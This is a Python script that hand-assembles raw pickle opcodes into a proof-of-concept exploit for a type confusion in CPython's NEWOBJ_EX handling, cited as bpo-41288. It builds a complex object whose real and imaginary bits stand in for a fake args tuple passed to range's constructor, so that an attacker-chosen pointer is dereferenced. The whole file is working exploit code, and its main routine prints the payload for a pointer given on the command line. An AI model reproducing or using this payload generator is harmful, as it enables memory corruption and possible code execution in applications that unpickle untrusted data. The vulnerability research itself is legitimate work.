"""Hand assembler for raw pickle opcodes + the NEWOBJ_EX/range/complex confusion.

Bug (bpo-41288, CPython 3.10.0a0): load_newobj_ex calls
  cls->tp_new(cls, args, kwargs)
without checking args is a tuple / kwargs is a dict.
range_new -> range_from_array(type, (char*)args+24, *(ssize_t*)(args+16))
so with args = a complex object:
  num_args = raw bits of cval.real  (offset 16)
  args[0]  = raw bits of cval.imag  (offset 24)  -> PyNumber_Index(that ptr)
"""
import struct

# ---- pickle opcodes ----
PROTO       = b'\x80'
FRAME       = b'\x95'
GLOBAL      = b'c'          # c<module>\n<name>\n
STACK_GLOBAL= b'\x93'
SHORT_BINUNICODE = b'\x8c'  # \x8c <len:1> <utf8>
BINFLOAT    = b'G'          # G <double big-endian 8 bytes>
BININT      = b'J'          # J <int32 le>
BININT1     = b'K'          # K <uint8>
BININT2     = b'M'          # M <uint16 le>
LONG1       = b'\x8a'       # \x8a <len:1> <little-endian signed bytes>
BINBYTES    = b'B'          # B <len:4 le> <bytes>
SHORT_BINBYTES = b'\xc4'    # \xc4 <len:1> <bytes>
EMPTY_TUPLE = b')'
TUPLE1      = b'\x85'
TUPLE2      = b'\x86'
TUPLE3      = b'\x87'
MARK        = b'('
TUPLE       = b't'
EMPTY_DICT  = b'}'
EMPTY_LIST  = b']'
EMPTY_SET   = b'\x8f'       # protocol 4
REDUCE      = b'R'
NEWOBJ      = b'\x81'
NEWOBJ_EX   = b'\x92'
BINPUT      = b'q'          # q <idx:1>
LONG_BINPUT = b'r'
BINGET      = b'h'          # h <idx:1>
LONG_BINGET = b'j'
MEMOIZE     = b'\x94'
POP         = b'0'
STOP        = b'.'

def gpu_global(module, name):
    return GLOBAL + module.encode() + b'\n' + name.encode() + b'\n'

def sbu(s):
    b = s.encode()
    assert len(b) < 256
    return SHORT_BINUNICODE + bytes([len(b)]) + b

def stack_global(module, name):
    return sbu(module) + sbu(name) + STACK_GLOBAL

def binfloat_raw(raw8):
    """Emit a BINFLOAT whose IN-MEMORY (native little-endian) 8 bytes == raw8."""
    assert len(raw8) == 8
    d = struct.unpack('<d', raw8)[0]
    return BINFLOAT + struct.pack('>d', d)

def binfloat_u64(val):
    return binfloat_raw(struct.pack('<Q', val & 0xFFFFFFFFFFFFFFFF))

def shortbinbytes(b):
    assert len(b) < 256
    return SHORT_BINBYTES + bytes([len(b)]) + b

def binbytes(b):
    return BINBYTES + struct.pack('<I', len(b)) + b

# ---- the confusion ----
def make_complex_args(num_args_raw, ptr):
    """Build a `complex` object usable as fake `args`:
       ob_size (offset16) = num_args_raw  (choose 1/2/3)
       args[0] (offset24) = ptr
    via REDUCE: complex(real, imag) with real bits=num_args_raw, imag bits=ptr.
    Assumes builtins.complex already handled by find_class.
    Leaves the complex object on the stack."""
    out = b''
    out += gpu_global('builtins', 'complex')
    out += binfloat_u64(num_args_raw)   # real -> ob_size
    out += binfloat_u64(ptr)            # imag -> args[0]
    out += TUPLE2
    out += REDUCE
    return out

def newobj_ex_range(ptr, num_args=1):
    """Full stream: range.tp_new(range, complex(num_args, ptr), {}) -> PyNumber_Index(ptr)."""
    out = PROTO + b'\x02'
    out += gpu_global('builtins', 'range')      # cls
    out += make_complex_args(num_args, ptr)     # args (complex)
    out += EMPTY_DICT                            # kwargs
    out += NEWOBJ_EX
    out += STOP
    return out

if __name__ == '__main__':
    import sys
    ptr = int(sys.argv[1], 0) if len(sys.argv) > 1 else 1
    p = newobj_ex_range(ptr)
    sys.stdout.write(p.hex())
